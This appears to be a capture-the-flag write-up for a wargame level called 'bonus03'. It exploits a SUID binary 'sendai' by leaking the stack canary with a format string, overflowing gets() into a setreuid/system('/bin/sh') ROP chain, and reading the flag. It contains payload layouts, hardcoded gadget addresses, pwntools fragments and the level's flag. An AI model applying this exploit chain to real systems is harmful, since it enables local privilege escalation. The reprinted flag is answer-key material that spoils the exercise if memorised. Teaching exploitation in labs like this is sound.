# RainFall bonus03 — `sendai` (command protocol + format-string canary leak + gets ROP)

- **Goal**: Exploit the SUID binary `/home/bonus03/sendai` (SUID flagbonus03, uid 1030) to get a shell and read `/home/flagbonus03/.pass`.
- **Flag**: `mrc2jp0jsvklrfhjsh5uuwmk26yzyxgq`
- **Vulnerability**: the `SEND` command provides both `gets` (overflow) and `printf(input)` (format string).
- **Technique**: use the command loop to **leak the canary via format string → gets stack overflow ROP** (`setreuid`+`system`).
- **Significance**: the hardest hybrid — stack ROP (07–10) combined with a protocol structure.

---

## 1. Protections

| Protection | State | Response |
| --- | --- | --- |
| Stack Canary | Enabled | leak via format string, re-insert on overflow |
| NX | Enabled | ROP |
| PIE | Enabled | fixed since ASLR off (`info_leak` leaks a PIE addr, unused) |
| Full RELRO | Enabled | GOT not writable → stack ROP |
| ASLR | Disabled | libc fixed → leak **only the canary** |

---

## 2. Structure & Commands

```c
struct conn {               // global conns[8], stride 0x38
  int id; int token; int active;   // +0x00/+0x04/+0x08
  char name[0x20];                 // +0x0c
  void (*disconnect)(int);         // +0x30
};
// handle_command: fgets line by line in a loop until QUIT; info_leak() each iteration
```

| Command | Action |
| --- | --- |
| `CONNECT:<n>` | `conns[n].active = 1` |
| `SEND:<n>` | requires active → `gets(rbp-0x90)` + `printf(input)` |
| `DISCONNECT:<n>` | `conns[n].disconnect(n)` — function-pointer call |
| `QUIT` | return |

---

## 3. Vulnerability — one `SEND` gives two bugs

1. **`gets(rbp-0x90)` unbounded overflow**: buffer → canary (`rbp-0x8`) = **0x88 = 136 bytes**.
2. **`printf(rbp-0x90)` format string**: the gets-read input is used as the format → `%p` leaks the canary.

> **Command C is a trap**: `disconnect(n)`'s argument is the **integer index `n`** (not a pointer) → overwriting `disconnect` with `system` yields `system(integer)`, useless. So not function-pointer hijack (bonus01/02 style) but **gets stack ROP** (level09/10 style) is the answer.

---

## 4. Exploit — call command B twice (using the loop)

`SEND` provides both leak and overflow but shares the input (printf uses what gets read) → **split the calls**.
```
1) CONNECT:0                 -> active
2) SEND:0 ; "%28$p..%41$p"   -> printf leaks canary (%33$p); 83B < 136B so leak only
3) SEND:0 ; <overflow>       -> gets: 136 + canary + 8 + ROP
4) QUIT                      -> return -> passes canary -> ROP
```

**Canary position `%33$p`**: `sub rsp,0xe0` → canary `rbp-0x8=rsp+0xd8`, `%N$p=[rsp+(N-6)*8]` → `(N-6)*8=0xd8` → **N=33**. (Same `0x..00` at `%33$p`·`%37$p`. Heuristic: low byte `00`, not `0x7f`/`0x55` prefix, no `0x0a`.)

**Overflow payload:**
```
[0x00] "A"*136       # gets buffer ~ just before canary
[0x88] p64(canary)   # re-insert leaked canary
[0x90] "B"*8         # saved rbp
[0x98] ROP           # from the return address
```

### Stack diagram — `SEND` handler frame at `gets(rbp-0x90)`

```
 high addr ┌────────────────────────┐
 off 0x98  │ ROP chain               │ ◄── setreuid(1030,1030); system("/bin/sh")
           ├────────────────────────┤ ◄── return address  (taken when QUIT returns)
 off 0x90  │ saved RBP      (8)       │ ◄── b"B"*8
 off 0x88  │ stack canary   (8)       │ ◄── p64(canary)  ← leaked by the SAME SEND's printf %33$p
           ├────────────────────────┤        (SEND is called twice: once to leak, once to overflow)
 off 0x00  │ buf (to canary = 136)   │ ◄── b"A"*136   gets() ▲
 low addr  └────────────────────────┘

payload = b"A"*136 + p64(canary) + b"B"*8 + rop
```

This is stack ROP, not a function-pointer hijack: `DISCONNECT`'s `disconnect(n)`
takes an **integer index**, so overwriting it would only give `system(<int>)`.

**ROP** (`main` has no `setreuid` → escalate directly):
```
setreuid(1030,1030)  ;  pop rdi; &"/bin/sh"  ;  system      (0 alignment rets here)
```
`gets` → every byte stays `0x0a`-free; if the random canary contains `0x0a`, that single-shot run fails → `run_all.sh` retries. Addresses **hardcoded** (ASLR off): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`. Delivery: pwntools + SSH, `recvuntil` on `Command:`/`Data for conn`. Alignment is hardcoded 0 (add a `ret` only if `system` segfaults).

---

## 5. Attack chain & result

```
CONNECT:0          -> active
SEND:0 + %33$p     -> leak canary
SEND:0 + payload   -> gets overflow (136 + canary + 8 + ROP)
QUIT               -> return -> setreuid(1030,1030); system("/bin/sh")
  -> cat /home/flagbonus03/.pass
```
```
canary = 0x786d0666b807f400
uid=1030(flagbonus03) gid=1016(bonus03) ...
mrc2jp0jsvklrfhjsh5uuwmk26yzyxgq
```

---

## 6. Likely Q&A

- **Why call command B twice?** → One call can't do both leak and overflow (shared input); the loop lets us split them.
- **Why not function-pointer hijack?** → `disconnect(n)`'s integer arg makes `system(integer)` useless → pivot to stack ROP.
- **What to leak?** → Just the canary (ASLR off → no PIE/libc leak needed).
- **Sync?** → Match the repeated prompts (`Command:`/`Data for conn`) with cursor-based sequential waits.

## 7. Stack 16-byte alignment — the one-bit `ret` knob

**Symptom.** With an extra alignment gadget in the chain:
```python
rop += p64(RET_GADGET)   # this line present
```
login OK, canary leak OK, `setreuid` runs — but **the shell never spawns and the process hits EOF with no crash message**. Commenting this line out (0 alignment `ret`s) spawns the shell.

**Cause — 16-byte alignment.** `system()` internally uses SSE instructions such as `movaps`, which **require their operand to be 16-byte aligned**. The x86-64 ABI guarantees "on entry via `call`, the stack is aligned", but **ROP enters via `ret`**, so the alignment responsibility is pushed onto the payload.

**What one `ret` does.** There are only two alignment states (aligned ≡0 / misaligned ≡8, mod 16). Every ROP slot is 8 bytes, so a single `ret` moves RSP by 8 = **flips the alignment parity once**. These three binaries are **already aligned**; the `ret` I had borrowed from the level07 recipe therefore **broke** alignment → instant death inside `system`'s `movaps`.

(Per binary: level06 = 0, level07 = 1, bonus03/04/05 = 0 is correct. The parity is fixed by the vulnerable frame size and the number of push/ret hops taken to reach `system`.)

**Termination is a CPU exception, not a watchdog.** No monitor or security guard detects and kills it — the **CPU itself** raises a **#GP (General Protection) exception** because an unaligned `movaps` is illegal, and the **kernel converts it to SIGSEGV**. This differs from an ordinary segfault (bad **address** → #PF): here the address is valid, the instruction is simply **illegal at that alignment**.

| Case | Cause | CPU exception |
| --- | --- | --- |
| Ordinary segfault | bad address access | #PF |
| This alignment crash | address valid, alignment rule violated | #GP |

**Why `movaps`.** The compiler trusts the ABI alignment guarantee and emits the fast alignment-only instruction (`movaps`); the unaligned-tolerant `movups` would not have faulted. ROP breaking the ABI guarantee is what turns it into a landmine.

> **Bottom line**: `system` requires 16-byte alignment → one `ret` shifts RSP by 8 and toggles alignment. These binaries start aligned, so adding that `ret` misaligns them and `system`'s `movaps` makes the CPU throw #GP (kernel → SIGSEGV). Alignment is a per-binary **1-bit knob you add/remove a `ret` to match** — hardcoded to **0 `ret`s** here; add one only if `system` segfaults.

---

## 8. Cleanup stabilization — `recvall` → `recvrepeat`

An earlier version ended with:
```python
io.sendline(b'cat /home/flagbonus03/.pass; exit')
print(io.recvall(timeout=3).decode(errors='replace'))
io.close()
```
On the ~1/8 runs where the random canary contains a `0x0a` byte, `gets()` truncates the payload, **no shell spawns, and `sendai` keeps looping and printing its `Command:` prompt**. `recvall` receives *until EOF*; because the prompt stream keeps arriving, its timeout keeps resetting and it **never returns** → the run hangs for minutes (not a crash — just a stuck read).

Fix — bound the read and close explicitly (identical ending to bonus04/05):
```python
sleep(0.5)                            # let system()'s shell spawn
io.sendline(b'cat /home/flagbonus03/.pass')
print(io.recvrepeat(2).decode(errors='replace'))   # hard 2s cap, no EOF-wait
io.close()                            # close explicitly so cleanup can't hang
```
`recvrepeat(2)` returns after a **hard 2-second cap** regardless of incoming data, and `io.close()` then returns immediately even while `sendai` is still alive. Verified: 6/6 runs ~8s with the flag, and a deliberate failure-path probe returned the read in 2.0s with `close` at 0.0s.

---

## References
- nm: https://man7.org/linux/man-pages/man1/nm.1.html
- format string / ret2libc: https://ir0nstone.gitbook.io/notes/binexp
- Full RELRO: https://www.redhat.com/en/blog/hardening-elf-binaries-using-relocation-read-only-relro

> **Fact-check**: canary (`%33$p`), padding (136), libc offsets, flagbonus03 uid (1030) — measured on this machine (ASLR off, glibc 2.39).
